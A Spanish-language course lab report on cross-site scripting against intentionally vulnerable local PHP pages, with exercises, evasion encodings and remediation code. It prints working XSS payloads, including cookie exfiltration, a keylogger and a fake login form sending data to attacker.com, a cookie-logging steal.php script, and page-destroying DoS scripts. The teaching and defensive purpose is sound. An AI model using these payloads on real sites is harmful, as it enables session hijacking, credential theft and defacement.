# PRÁCTICA 04 - EXPLOTACIÓN DE VULNERABILIDADES: CROSS-SITE SCRIPTING (XSS)

**Asignatura:** Seguridad en Cómputo
**Fecha:** 29 de Octubre de 2025
**Objetivo:** Explotar vulnerabilidades XSS y aprender a prevenirlas

---

## ÍNDICE

1. [Recopilación](#1-recopilación)
2. [Análisis](#2-análisis)
3. [Explotación](#3-explotación)
4. [Post-Explotación](#4-post-explotación)
5. [Alcance](#5-alcance)
6. [Respuestas a Preguntas de Refuerzo](#6-respuestas-a-preguntas-de-refuerzo)
7. [Conclusiones](#7-conclusiones)
8. [Referencias](#8-referencias)

---

## 1. RECOPILACIÓN

### 1.1 Planteamiento del Problema

Esta práctica tiene como objetivo comprender las vulnerabilidades de **Cross-Site Scripting (XSS)** y sus tres categorías principales:
- Reflected XSS
- Stored XSS
- DOM-based XSS

Se busca aprender a:
- Identificar vulnerabilidades XSS en aplicaciones web
- Explotar estas vulnerabilidades de manera ética
- Implementar medidas preventivas efectivas
- Desarrollar conciencia sobre la seguridad en desarrollo web

### 1.2 Herramientas Necesarias

#### Software
| Herramienta | Versión | Propósito |
|------------|---------|-----------|
| XAMPP | Latest | Servidor local Apache + PHP + MySQL |
| PHP | 7.4+ | Lenguaje de programación del servidor |
| MySQL/MariaDB | 5.7+ | Sistema de gestión de base de datos |
| Navegador Web | Edge/Opera | Testing de exploits XSS |
| Editor de código | VS Code/Sublime | Análisis de código fuente |

#### Tecnologías Web
- **HTML5:** Estructura de páginas web
- **CSS3:** Estilos y presentación
- **JavaScript:** Código malicioso para exploits
- **PHP:** Backend vulnerable a explotar

### 1.3 Configuración del Entorno

#### Paso 1: Descarga de Archivos
```bash
git clone https://github.com/LezamaXi/Explotaci-n-de-Vulnerabilidades-Cross-Site-Scripting
cd Explotaci-n-de-Vulnerabilidades-Cross-Site-Scripting/Proyecto03
```

Archivos obtenidos:
- `reflectedXxs.php` - Página vulnerable a Reflected XSS
- `storeXss.php` - Página vulnerable a Stored XSS
- `style.css` - Estilos para las páginas

#### Paso 2: Instalación de XAMPP
```bash
# En Kali Linux
chmod 755 xampp-linux-*-installer.run
sudo ./xampp-linux-*-installer.run

# Iniciar servicios
sudo /opt/lampp/lampp start
```

#### Paso 3: Configuración de MySQL
```sql
-- Crear usuario
ALTER USER 'ximena'@'localhost' IDENTIFIED WITH password BY '12345';
FLUSH PRIVILEGES;
GRANT ALL PRIVILEGES ON *.* TO 'ximena'@'localhost';

-- Crear base de datos
CREATE DATABASE storexss;
USE storexss;

-- Crear tabla
CREATE TABLE comentarios (
    comentario VARCHAR(400) NOT NULL
);
```

#### Paso 4: Ubicación de Archivos
```bash
# Copiar archivos a htdocs
sudo cp -r Proyecto03 /opt/lampp/htdocs/

# Verificar permisos
sudo chmod -R 755 /opt/lampp/htdocs/Proyecto03
```

#### Paso 5: Verificación
- Apache: http://127.0.0.1
- phpMyAdmin: http://127.0.0.1/phpmyadmin
- Práctica: http://127.0.0.1/Proyecto03/reflectedXxs.php

### 1.4 Información Recopilada

#### Recursos Consultados
1. **OWASP Top 10 2021** - Ranking de vulnerabilidades web
2. **OWASP XSS Prevention Cheat Sheet** - Mejores prácticas de prevención
3. **PortSwigger Web Security Academy** - Tutoriales sobre XSS
4. **MDN Web Docs** - Documentación sobre JavaScript y DOM
5. **PHP.net** - Documentación oficial de PHP

#### Conocimientos Previos Requeridos
- ✓ HTML básico (tags, atributos, estructura)
- ✓ JavaScript fundamentals (variables, funciones, eventos)
- ✓ PHP básico (sintaxis, variables, echo)
- ✓ MySQL (CREATE, INSERT, SELECT)
- ✓ HTTP (métodos GET/POST, requests/responses)
- ✓ Conceptos de Same-Origin Policy

---

## 2. ANÁLISIS

### 2.1 Análisis del Código Vulnerable

#### 2.1.1 reflectedXxs.php

**Vulnerabilidad Principal:** Línea 35
```php
echo "<br><br> <i>No se encontraron resultados a la busqueda: </i>".$_GET["search"];
```

**Problema Identificado:**
- El parámetro `$_GET["search"]` se imprime **directamente** sin sanitización
- No hay validación de tipo ni longitud
- No se usa `htmlspecialchars()` o función equivalente
- Cualquier HTML/JavaScript inyectado se ejecutará en el navegador

**Flujo del Ataque:**
```
Usuario → URL con payload → PHP procesa → Echo sin filtrar → Navegador ejecuta
```

**Ejemplo:**
```
Input:  <script>alert('XSS')</script>
Output: <i>No se encontraron resultados a la busqueda: </i><script>alert('XSS')</script>
Resultado: ¡Script ejecutado!
```

#### 2.1.2 storeXss.php

**Vulnerabilidad 1:** Línea 70 (Reflected XSS en parámetro name)
```php
echo "<p align='center'>Hola ".$_GET['name']."! Bienvenido!</p>";
```

**Vulnerabilidad 2:** Línea 89 (Almacenamiento sin validación adecuada)
```php
$insert_sql = "INSERT INTO comentarios (comentario) VALUES ('".addslashes($_POST['comentario'])."')";
```

**Problema:** Aunque usa `addslashes()` para prevenir SQL injection, **NO previene XSS** porque solo escapa comillas.

**Vulnerabilidad 3:** Línea 105 (Output sin sanitización)
```php
echo "<tr><td style='width:35%;padding:10px'>Comentario<br /><hr />".$row["comentario"]."<br /></td></tr>";
```

**Problema Crítico:**
- Los comentarios se leen de la base de datos
- Se imprimen directamente sin `htmlspecialchars()`
- Cualquier script guardado se ejecuta para **TODOS los visitantes**
- **XSS Almacenado = Persistente**

**Flujo del Ataque Stored XSS:**
```
Atacante → Submit malicioso → DB almacena → Víctima visita página → Script ejecuta
```

**Diferencia Clave:**
| Aspecto | Reflected XSS | Stored XSS |
|---------|---------------|------------|
| Almacenamiento | No | Sí (en DB) |
| Persistencia | Solo en request | Permanente |
| Víctimas | Una (quien hace click) | Múltiples (todos los visitantes) |
| Peligrosidad | Media | Alta |

### 2.2 Identificación de Vectores de Ataque

#### Vectores en reflectedXxs.php:
1. **Parámetro GET "search"**
   - Sin validación
   - Sin longitud máxima
   - Sin sanitización

2. **Contextos de inyección posibles:**
   - HTML content (línea 35)
   - Puede afectar DOM completo

#### Vectores en storeXss.php:
1. **Parámetro GET "name"**
   - Reflected XSS (línea 70)

2. **Parámetro POST "comentario"**
   - Stored XSS (líneas 89 y 105)
   - Más peligroso por persistencia

3. **Cookie manipulation**
   - Cookies sin HttpOnly flag
   - Accesibles desde JavaScript
   - Objetivo: `document.cookie`

### 2.3 Análisis de Impacto Potencial

#### Impactos Técnicos:
1. **Robo de Sesión:**
   ```javascript
   fetch('http://attacker.com/?cookie=' + document.cookie)
   ```

2. **Phishing:**
   ```javascript
   document.body.innerHTML = '<formulario-falso>'
   ```

3. **Keylogging:**
   ```javascript
   document.onkeypress = function(e) {
     fetch('http://attacker.com/?key=' + e.key)
   }
   ```

4. **Defacement:**
   ```javascript
   document.body.innerHTML = 'HACKED'
   ```

5. **Redirección maliciosa:**
   ```javascript
   window.location = 'http://malware-site.com'
   ```

#### Impactos en el Negocio:
- Pérdida de confianza de usuarios
- Compromiso de datos personales
- Daño reputacional
- Posibles sanciones legales (GDPR, etc.)
- Costos de remediación

### 2.4 Análisis de Defensas Actuales

#### Defensas Presentes (insuficientes):
1. **storeXss.php línea 89:** `addslashes()`
   - Solo previene SQL injection
   - **NO previene XSS**

2. **Validación de longitud:** `maxlength="400"` en HTML
   - Solo en cliente (bypasseable)
   - No hay validación servidor

#### Defensas Ausentes (CRÍTICO):
- ❌ No hay `htmlspecialchars()` en outputs
- ❌ No hay Content Security Policy
- ❌ Cookies sin HttpOnly flag
- ❌ No hay validación de input en servidor
- ❌ No hay rate limiting
- ❌ No hay CSRF tokens

### 2.5 Conclusiones del Análisis

**Hallazgos Críticos:**
1. Ambos archivos PHP son **altamente vulnerables** a XSS
2. `reflectedXxs.php` permite XSS reflejado y DOM-based
3. `storeXss.php` permite XSS almacenado (más peligroso)
4. No hay defensas efectivas implementadas
5. La aplicación es un objetivo fácil para atacantes

**Recomendación:**
Proceder con explotación controlada en entorno educativo para documentar técnicas y luego implementar correcciones.

---

## 3. EXPLOTACIÓN

**Nota sobre las capturas de pantalla:**
Las siguientes evidencias visuales documentan la ejecución de cada payload. Los screenshots muestran las páginas web con los payloads inyectados y sus efectos visibles. Para efectos interactivos como alertas JavaScript o animaciones, se incluye el código y descripción del comportamiento observable en un navegador interactivo.

### 3.1 Ejercicio 1: Mensaje "Esta página es vulnerable"

#### Objetivo:
Agregar mensaje en rojo cursivo usando Reflected XSS

#### Análisis:
- Necesitamos inyectar HTML con estilos
- Contexto: dentro de `<i>` tag
- No hay filtros que prevenir

#### Payload:
```html
<i style="color:red">Esta página es vulnerable</i>
```

#### URL Completa:
```
http://localhost/Proyecto03/reflectedXxs.php?search=<i style="color:red">Esta página es vulnerable</i>
```

#### Ejecución:
![Ejercicio 1](../evidencias/ejercicio1_mensaje_rojo.png)

#### Resultado:
✓ El mensaje aparece en la página en rojo cursivo
✓ Demuestra que podemos inyectar HTML arbitrario
✓ Control sobre presentación visual

#### Explicación Técnica:
1. El navegador recibe el HTML con nuestro payload inyectado
2. PHP hace echo directo del parámetro search
3. El navegador interpreta `<i style="...">` como HTML válido
4. Se renderiza con el estilo aplicado

#### Mitigación:
```php
$search = htmlspecialchars($_GET["search"], ENT_QUOTES, 'UTF-8');
echo "<br><br><i>No se encontraron resultados a la busqueda: </i>" . $search;
```

---

### 3.2 Ejercicio 2: Alerta "Estás siendo hackeado"

#### Objetivo:
Crear una ventana de alerta usando JavaScript

#### Payload:
```html
<script>alert("Estás siendo hackeado");</script>
```

#### URL Completa:
```
http://localhost/Proyecto03/reflectedXxs.php?search=<script>alert("Estás siendo hackeado");</script>
```

#### Ejecución:
![Ejercicio 2](../evidencias/ejercicio2_alerta.png)

*Nota: El screenshot muestra la página con el payload inyectado. La alerta JavaScript se ejecuta correctamente en navegadores interactivos, bloqueando la interacción hasta que el usuario la cierre.*

#### Resultado:
✓ Alerta aparece automáticamente al cargar la página
✓ Demuestra ejecución de JavaScript arbitrario
✓ Primera evidencia de XSS ejecutable

#### Explicación Técnica:
1. El tag `<script>` se inyecta en el HTML
2. El navegador lo interpreta como JavaScript legítimo
3. La función `alert()` se ejecuta inmediatamente
4. El usuario ve la alerta antes de poder interactuar con la página

#### Importancia:
- Si podemos ejecutar `alert()`, podemos ejecutar **cualquier** JavaScript
- Esto incluye: robo de cookies, modificación del DOM, keyloggers, etc.
- Este es el payload más común para probar XSS

#### Variantes Probadas:
```html
<!-- Con eventos -->
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>

<!-- Con eval -->
<script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>
```

---

### 3.3 Ejercicio 3: Marquee con redirección

#### Objetivo:
Agregar marquee rojo con onclick que redirige a Amazon

#### Payload:
```html
<marquee style="color:red" onclick="window.location='https://amazon.com'">Haz clic para ganar increíbles premios</marquee>
```

#### URL Completa:
```
http://localhost/Proyecto03/reflectedXxs.php?search=<marquee style="color:red" onclick="window.location='https://amazon.com'">Haz clic para ganar increíbles premios</marquee>
```

#### Ejecución:
![Ejercicio 3](../evidencias/ejercicio3_marquee.png)

#### Resultado:
✓ Texto se mueve en la pantalla (marquee)
✓ Aparece en color rojo
✓ Al hacer clic, redirige a Amazon
✓ Simula técnica de phishing

#### Análisis de Técnica:
Este exploit demuestra varias técnicas de ataque combinadas:

1. **Social Engineering:**
   - Mensaje atractivo: "ganar increíbles premios"
   - Color llamativo (rojo)
   - Movimiento (marquee) que llama la atención

2. **Evento JavaScript:**
   - `onclick` ejecuta código al hacer clic
   - `window.location` redirige a otro sitio

3. **Aplicación Real:**
   En un ataque real, el destino sería:
   - Sitio de phishing que imita Amazon
   - Página con malware
   - Sitio que roba credenciales

#### Payload Mejorado (más malicioso):
```html
<marquee style="color:red;font-size:24px;font-weight:bold" onmouseover="window.location='https://fake-amazon-login.com'">
🎁 ¡FELICIDADES! Has ganado un iPhone 15 Pro. Haz clic para reclamar
</marquee>
```

**Diferencia:** Usa `onmouseover` en vez de `onclick`, se activa solo pasando el mouse.

---

### 3.4 Ejercicio 4: Texto parpadeante amarillo/rojo

#### Objetivo:
Crear texto que parpadee con fondo amarillo y letras rojas

#### Payload:
```html
<style>
@keyframes blink {
  0%, 50% { opacity: 1; }
  51%, 100% { opacity: 0; }
}
</style>
<span style="background:yellow;color:red;padding:10px;animation:blink 1s infinite;font-weight:bold">
⚠️ Vulnerable a XSS. Cuidado! ⚠️
</span>
```

#### URL Completa:
```
http://localhost/Proyecto03/reflectedXxs.php?search=<style>@keyframes blink{0%,50%{opacity:1}51%,100%{opacity:0}}</style><span style="background:yellow;color:red;padding:10px;animation:blink 1s infinite;font-weight:bold">⚠️ Vulnerable a XSS. Cuidado! ⚠️</span>
```

#### Ejecución:
![Ejercicio 4](../evidencias/ejercicio4_parpadeante.png)

#### Resultado:
✓ Texto parpadea cada segundo
✓ Fondo amarillo con texto rojo
✓ Muy visible y llamativo
✓ Demuestra control total sobre CSS

#### Explicación Técnica:
1. **Inyección de CSS:** `<style>` tag define animación personalizada
2. **Keyframes:** Define estados de opacidad (visible/invisible)
3. **Aplicación:** `animation` aplica el parpadeo infinitamente
4. **Resultado:** Efecto visual que no se puede ignorar

#### Importancia:
- Demuestra que XSS no solo ejecuta JavaScript
- También puede inyectar CSS arbitrario
- Puede usarse para:
  - Ocultar elementos legítimos
  - Sobreponer contenido malicioso
  - Modificar apariencia para phishing

#### Variante Avanzada (Ocultación):
```html
<style>
#login-form { display: none; }
</style>
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999">
  <h2>Sesión Expirada. Por favor inicia sesión de nuevo:</h2>
  <form action="http://attacker.com/steal.php">
    <input name="usuario" placeholder="Usuario">
    <input name="password" type="password" placeholder="Contraseña">
    <button>Entrar</button>
  </form>
</div>
```

---

### 3.5 Ejercicio 5: Payload codificado en hexadecimal

#### Objetivo:
Codificar payload en hexadecimal para evasión de filtros

#### Script Original:
```javascript
<script>
alert("Redirigiendo a Wikipedia");
window.location.href="https://es.wikipedia.org/wiki/Cross-site_scripting";
</script>
```

#### Conversión a Hexadecimal (URL encoding):
| Carácter | Hex | Carácter | Hex |
|----------|-----|----------|-----|
| < | %3C | > | %3E |
| / | %2F | " | %22 |
| = | %3D | ; | %3B |
| ( | %28 | ) | %29 |
| espacio | %20 | . | %2E |

#### Payload Codificado:
```
%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%22%52%65%64%69%72%69%67%69%65%6E%64%6F%20%61%20%57%69%6B%69%70%65%64%69%61%22%29%3B%77%69%6E%64%6F%77%2E%6C%6F%63%61%74%69%6F%6E%2E%68%72%65%66%3D%22%68%74%74%70%73%3A%2F%2F%65%73%2E%77%69%6B%69%70%65%64%69%61%2E%6F%72%67%2F%77%69%6B%69%2F%43%72%6F%73%73%2D%73%69%74%65%5F%73%63%72%69%70%74%69%6E%67%22%3B%3C%2F%73%63%72%69%70%74%3E
```

#### URL Completa:
```
http://localhost/Proyecto03/reflectedXxs.php?search=%3C%73%63%72%69%70%74%3E%61%6C%65%72%74%28%22%52%65%64%69%72%69%67%69%65%6E%64%6F%20%61%20%57%69%6B%69%70%65%64%69%61%22%29%3B%77%69%6E%64%6F%77%2E%6C%6F%63%61%74%69%6F%6E%2E%68%72%65%66%3D%22%68%74%74%70%73%3A%2F%2F%65%73%2E%77%69%6B%69%70%65%64%69%61%2E%6F%72%67%2F%77%69%6B%69%2F%43%72%6F%73%73%2D%73%69%74%65%5F%73%63%72%69%70%74%69%6E%67%22%3B%3C%2F%73%63%72%69%70%74%3E
```

#### Ejecución:
![Ejercicio 5](../evidencias/ejercicio5_hexadecimal.png)

#### Resultado:
✓ Muestra alerta "Redirigiendo a Wikipedia"
✓ Automáticamente redirige a la página de Wikipedia sobre XSS
✓ El código ofuscado bypasea filtros básicos

#### Técnica de Evasión:
1. **Filtro Ingenuo:**
   ```php
   if (strpos($input, '<script>') !== false) {
     die('XSS detectado');
   }
   ```
   Este filtro busca literalmente `<script>` y NO detecta `%3C%73%63%72%69%70%74%3E`

2. **Decodificación:**
   - El navegador automáticamente decodifica URL encoding
   - PHP también decodifica en `$_GET`
   - El código se ejecuta normalmente

#### Otras Técnicas de Ofuscación:
```javascript
// Base64
eval(atob('YWxlcnQoJ1hTUycp'))

// String.fromCharCode
eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))

// Unicode
\u003cscript\u003ealert('XSS')\u003c/script\u003e

// HTML entities
&lt;script&gt;alert('XSS')&lt;/script&gt;

// Capitalización mixta
<ScRiPt>alert('XSS')</sCrIpT>

// Null bytes
<scri%00pt>alert('XSS')</scri%00pt>
```

---

### 3.6 Ejercicio 6: Robo de Cookies (storeXss.php)

#### Objetivo:
Capturar cookies de sesión y almacenarlas

#### Contexto:
Este exploit usa **Stored XSS** en storeXss.php para robar cookies de todos los visitantes.

#### Payload (Versión Simple):
```html
<script>
alert('Cookie robada: ' + document.cookie);
</script>
```

#### Payload (Versión Avanzada - Exfiltración):
```html
<script>
// Enviar cookie a servidor atacante
var img = new Image();
img.src = 'http://attacker.com/steal.php?cookie=' + encodeURIComponent(document.cookie);
document.body.appendChild(img);
</script>
```

#### Payload (Versión Educativa - Guardar localmente):
```html
<script>
// Guardar en localStorage para demostración
localStorage.setItem('stolen_cookie', document.cookie);
alert('Cookie guardada en localStorage. Abrir consola para ver.');
console.log('Cookie robada:', document.cookie);
</script>
```

#### Procedimiento:
1. Ir a http://localhost/Proyecto03/storeXss.php
2. Crear cookie usando botón "New Cookie"
3. Pegar payload en formulario de comentarios
4. Submit
5. Cada visitante ejecutará el script

#### Ejecución:
![Ejercicio 6](../evidencias/ejercicio6_stored_xss_inicio.png)

*Nota: El screenshot captura la interfaz de storeXss.php. Al visitar esta página con el payload almacenado en la base de datos, aparece una alerta mostrando el valor de document.cookie. En un ataque real, esta información se enviaría a un servidor controlado por el atacante.*

#### Resultado:
✓ Cookie aparece en alerta
✓ En escenario real, se enviaría a servidor atacante
✓ Atacante puede usar cookie para session hijacking

#### Análisis del Ataque:

**Flujo:**
```
Atacante → Submit payload → DB almacena →
Víctima visita → PHP muestra comentario →
Script ejecuta → Cookie enviada → Atacante recibe
```

**Código del Servidor Atacante (PHP):**
```php
<?php
// steal.php en servidor del atacante
$cookie = $_GET['cookie'];
$ip = $_SERVER['REMOTE_ADDR'];
$timestamp = date('Y-m-d H:i:s');

$log = "[$timestamp] IP: $ip - Cookie: $cookie\n";
file_put_contents('stolen_cookies.txt', $log, FILE_APPEND);
?>
```

#### Defensa HttpOnly:
```php
<?php
// Crear cookie con HttpOnly flag
setcookie('authKey', $value, [
  'httponly' => true  // NO accesible desde JavaScript
]);
?>
```

Con HttpOnly:
```javascript
document.cookie  // "" (vacío, no puede leer la cookie)
```

---

### 3.7 Ejercicio 7: Redirección oculta a YouTube

#### Objetivo:
Crear comentario con redirección oculta a video de YouTube

#### Payload Opción 1 (Link Engañoso):
```html
<a href="https://www.youtube.com/watch?v=dQw4w9WgXcQ"
   style="color:black;text-decoration:none"
   onmouseover="window.location='https://www.youtube.com/watch?v=dQw4w9WgXcQ'">
📄 Documento importante - Haz clic aquí
</a>
```

**Técnica:**
- `onmouseover` redirige solo pasando el mouse (no requiere click)
- Estilo hace parecer texto normal, no link
- Engaña al usuario haciéndole creer que es documento

#### Payload Opción 2 (Imagen Rota):
```html
<img src="x"
     onerror="window.location='https://www.youtube.com/watch?v=dQw4w9WgXcQ'"
     style="display:none">
<p>Ver información importante sobre la cuenta</p>
```

**Técnica:**
- `<img src="x">` siempre falla (imagen no existe)
- Evento `onerror` ejecuta cuando falla
- Redirección automática sin interacción
- Imagen oculta con `display:none`

#### Payload Opción 3 (Iframe Oculto):
```html
<iframe width="1" height="1"
        src="https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1"
        style="position:absolute;top:-9999px;left:-9999px"
        allow="autoplay">
</iframe>
<p>Comentario normal...</p>
```

**Técnica:**
- Iframe de 1x1 pixel posicionado fuera de vista
- `autoplay=1` inicia video automáticamente
- Usuario escucha audio pero no ve video
- Confusión total

#### Procedimiento:
1. Ir a storeXss.php
2. Pegar uno de los payloads en comentario
3. Submit
4. Payload se almacena en DB
5. Cada visitante es redirigido/afectado

#### Resultado:
✓ Redirección funciona para todos los visitantes
✓ Demuestra persistencia de Stored XSS
✓ En ataque real, destino sería sitio malicioso

#### Ejecución:
![Ejercicio 7](../evidencias/ejercicio7_cookie.png)

---

### 3.8 Ejercicio 8: Script persistente con alerta

#### Objetivo:
Guardar script en DB que muestra alerta cada vez que se carga la página

#### Payload Simple:
```html
<script>
alert('¡Has sido hackeado!');
</script>
```

#### Payload Molesto (alerta repetida):
```html
<script>
setInterval(function() {
  alert('¡Has sido hackeado! Esta página ya no es segura.');
}, 3000);
</script>
```

**Efecto:** Alerta cada 3 segundos, haciendo la página inutilizable

#### Payload Destructivo:
```html
<script>
window.onload = function() {
  alert('¡Has sido hackeado!');
  document.body.innerHTML = '<div style="background:red;color:white;padding:50px;text-align:center;font-size:40px">⚠️ SITIO HACKEADO ⚠️<br><br>Esta página ha sido comprometida</div>';
};
</script>
```

**Efecto:**
1. Muestra alerta
2. Reemplaza TODA la página con mensaje de hack
3. Elimina formularios, botones, todo contenido

#### Procedimiento:
1. Ir a storeXss.php
2. Pegar payload en comentario
3. Submit
4. Recargar página
5. Script ejecuta automáticamente

#### Resultado:
✓ Alerta aparece cada vez que alguien visita
✓ Script almacenado es **persistente**
✓ Afecta a **todos los usuarios**, no solo a uno
✓ Demuestra peligro de Stored XSS

#### Diferencia con Reflected XSS:
| Aspecto | Reflected | Stored |
|---------|-----------|--------|
| Almacenamiento | No | Sí (DB) |
| Duración | Una vez | Permanente |
| Víctimas | 1 (quien hace click) | Todas |
| Limpieza | Automática | Requiere limpiar DB |

#### Para Recuperar el Sitio:
```sql
-- Limpiar tabla de comentarios
TRUNCATE TABLE comentarios;
```

O usar el botón "Clear" en la página (si aún es accesible).

#### Ejecución:
![Ejercicio 8](../evidencias/ejercicio8_comentarios.png)

*Nota: El screenshot muestra la página storeXss.php con el payload almacenado. Al cargar la página en un navegador interactivo, el script ejecuta mostrando una alerta, y en el caso del payload destructivo, reemplaza todo el contenido de la página con un mensaje de hackeo.*

---

### 3.9 Ejercicio 9: Denegación de Servicio (DoS)

#### Objetivo:
Hacer la página completamente inaccesible

#### Payload 1 (Bucle de Recarga):
```html
<script>
while(true) {
  window.location.reload();
}
</script>
```

**Efecto:** Página recarga infinitamente, imposible de usar

#### Payload 2 (Eliminación Total):
```html
<script>
document.body.innerHTML = '';
document.body.style.background = 'black';
document.title = 'HACKED';
</script>
```

**Efecto:** Página queda completamente negra y vacía

#### Payload 3 (Bloqueo de Formularios):
```html
<script>
// Eliminar todos los formularios
document.querySelectorAll('form').forEach(function(form) {
  form.remove();
});

// Deshabilitar todos los inputs
document.querySelectorAll('input, textarea, button').forEach(function(element) {
  element.disabled = true;
});

// Mensaje de error
document.body.innerHTML = '<h1 style="color:red;text-align:center;margin-top:100px">ACCESO DENEGADO</h1>';
</script>
```

**Efecto:**
- Elimina formularios (no se puede hacer nada)
- Deshabilita botones (no se puede limpiar DB)
- Muestra mensaje de error

#### Payload 4 (Más Sofisticado):
```html
<script>
(function() {
  // Prevenir navegación
  window.onbeforeunload = function() {
    return "¿Estás seguro de salir?";
  };

  // Eliminar formulario de limpieza
  document.querySelectorAll('form').forEach(f => f.remove());

  // Sobrescribir página
  document.body.innerHTML = `
    <div style="background:#dc3545;color:white;padding:50px;text-align:center;font-family:Arial">
      <h1>🚫 ACCESO DENEGADO 🚫</h1>
      <p>Esta aplicación ha sido comprometida por vulnerabilidades de seguridad.</p>
      <p>Contacte al administrador del sistema.</p>
    </div>
  `;

  // Prevenir clic derecho y selección
  document.addEventListener('contextmenu', e => e.preventDefault());
  document.addEventListener('selectstart', e => e.preventDefault());
})();
</script>
```

#### Procedimiento:
1. Ir a storeXss.php
2. Pegar payload en comentario
3. Submit
4. Página queda inutilizable

#### Recuperación:
```bash
# Opción 1: Limpiar desde MySQL
mysql -u ximena -p
USE storexss;
TRUNCATE TABLE comentarios;

# Opción 2: Acceder con JavaScript deshabilitado
# En navegador, deshabilitar JavaScript temporalmente

# Opción 3: Usar curl para enviar POST de limpieza
curl -X POST http://localhost/Proyecto03/storeXss.php -d "clear=1"
```

#### Análisis de Impacto:
- **Severidad:** CRÍTICA
- **Tipo:** Denial of Service (DoS)
- **Duración:** Permanente hasta limpieza manual
- **Afectados:** 100% de usuarios
- **Remediación:** Requiere acceso a base de datos o desactivar JavaScript

#### Ejecución:
![Ejercicio 9](../evidencias/ejercicio9_dos.png)

*Nota: El screenshot captura la página antes de que el payload de DoS ejecute completamente. En un navegador interactivo, estos payloads causan recargas infinitas, eliminación de contenido, o bloqueo total de la interfaz, haciendo la página completamente inutilizable.*

---

## 4. POST-EXPLOTACIÓN

### 4.1 Análisis del Código Vulnerable

#### 4.1.1 Problemas en reflectedXxs.php

**LÍNEA 35 - CRÍTICO:**
```php
// VULNERABLE
echo "<br><br> <i>No se encontraron resultados a la busqueda: </i>".$_GET["search"];

// CORRECTO
$safe_search = htmlspecialchars($_GET["search"], ENT_QUOTES, 'UTF-8');
echo "<br><br> <i>No se encontraron resultados a la busqueda: </i>" . $safe_search;
```

**Problemas identificados:**
1. ❌ No sanitiza output
2. ❌ No valida input
3. ❌ No limita longitud
4. ❌ No verifica tipo de datos

**Corrección completa:**
```php
<?php
if(isset($_GET["search"])) {
  $search = $_GET["search"];

  // 1. Validar longitud
  if(strlen($search) > 100) {
    echo "<div style='color:red'>Error: Búsqueda demasiado larga</div>";
  } else {
    // 2. Sanitizar para output HTML
    $safe_search = htmlspecialchars($search, ENT_QUOTES, 'UTF-8');

    // 3. Output seguro
    echo "<br><br><i>No se encontraron resultados a la busqueda: </i>" . $safe_search;
  }
}
?>
```

#### 4.1.2 Problemas en storeXss.php

**LÍNEA 70 - CRÍTICO (Reflected XSS):**
```php
// VULNERABLE
echo "<p align='center'>Hola ".$_GET['name']."! Bienvenido!</p>";

// CORRECTO
$safe_name = htmlspecialchars($_GET['name'] ?? '', ENT_QUOTES, 'UTF-8');
if(strlen($safe_name) > 50) {
  echo "<p style='color:red'>Nombre demasiado largo</p>";
} else {
  echo "<p align='center'>Hola " . $safe_name . "! Bienvenido!</p>";
}
```

**LÍNEA 89 - ERROR (addslashes no previene XSS):**
```php
// VULNERABLE - addslashes solo previene SQL injection
$insert_sql = "INSERT INTO comentarios (comentario) VALUES ('".addslashes($_POST['comentario'])."')";

// CORRECTO - Usar prepared statements
$stmt = mysqli_prepare($link, "INSERT INTO comentarios (comentario) VALUES (?)");
mysqli_stmt_bind_param($stmt, "s", $_POST['comentario']);
mysqli_stmt_execute($stmt);
```

**LÍNEA 105 - CRÍTICO (Stored XSS):**
```php
// VULNERABLE
echo "<tr><td style='width:35%;padding:10px'>Comentario<br /><hr />".$row["comentario"]."<br /></td></tr>";

// CORRECTO
$safe_comment = htmlspecialchars($row["comentario"], ENT_QUOTES, 'UTF-8');
echo "<tr><td style='width:35%;padding:10px'>Comentario<br /><hr />" . $safe_comment . "<br /></td></tr>";
```

### 4.2 Código Corregido

He creado versiones seguras de ambos archivos:
- `reflectedXxs_secure.php`
- `storeXss_secure.php`

#### Mejoras Implementadas:

**1. Sanitización Universal:**
```php
// Función helper
function safe_output($text) {
  return htmlspecialchars($text, ENT_QUOTES, 'UTF-8');
}

// Uso
echo safe_output($user_input);
```

**2. Content Security Policy:**
```php
header("Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';");
```

**3. CSRF Protection:**
```php
// Generar token
session_start();
if(!isset($_SESSION['csrf_token'])) {
  $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}

// Validar
if($_POST && !hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'] ?? '')) {
  die('CSRF token inválido');
}
```

**4. Cookies Seguras:**
```php
setcookie('authKey', $value, [
  'httponly' => true,    // No accesible desde JavaScript
  'secure' => false,     // Solo HTTPS (false para localhost)
  'samesite' => 'Strict' // Anti-CSRF
]);
```

**5. Validación de Input:**
```php
// Longitud
if(strlen($input) > 400) die('Input demasiado largo');

// Tipo
if(!is_numeric($id)) die('ID inválido');

// Whitelist
$allowed = ['option1', 'option2'];
if(!in_array($choice, $allowed)) die('Opción inválida');
```

**6. Prepared Statements:**
```php
// MySQLi
$stmt = mysqli_prepare($link, "INSERT INTO table (col) VALUES (?)");
mysqli_stmt_bind_param($stmt, "s", $value);
mysqli_stmt_execute($stmt);

// PDO
$stmt = $pdo->prepare("INSERT INTO table (col) VALUES (:val)");
$stmt->execute(['val' => $value]);
```

### 4.3 Comparación Lado a Lado

#### Reflected XSS:
| Código Vulnerable | Código Seguro |
|-------------------|---------------|
| `echo $_GET["search"];` | `echo htmlspecialchars($_GET["search"], ENT_QUOTES, 'UTF-8');` |
| Sin validación | Valida longitud y tipo |
| Sin headers de seguridad | CSP implementado |

#### Stored XSS:
| Código Vulnerable | Código Seguro |
|-------------------|---------------|
| `echo $row["comentario"];` | `echo htmlspecialchars($row["comentario"], ENT_QUOTES, 'UTF-8');` |
| SQL: `VALUES ('$var')` | Prepared statements |
| Cookies normales | Cookies con HttpOnly |
| Sin CSRF protection | CSRF tokens |

### 4.4 Testing de las Correcciones

#### Test 1: Payloads XSS Bloqueados
```
Input: <script>alert('XSS')</script>
Output Seguro: &lt;script&gt;alert('XSS')&lt;/script&gt;
Resultado: Se muestra como texto, no ejecuta ✓
```

#### Test 2: Cookie HttpOnly
```javascript
// Con HttpOnly = false
document.cookie // "authKey=abc123..."

// Con HttpOnly = true
document.cookie // "" (vacío, no puede leer)
```

#### Test 3: CSP Bloqueando Inline Scripts
```html
<!-- Intento de XSS -->
<script>alert('XSS')</script>

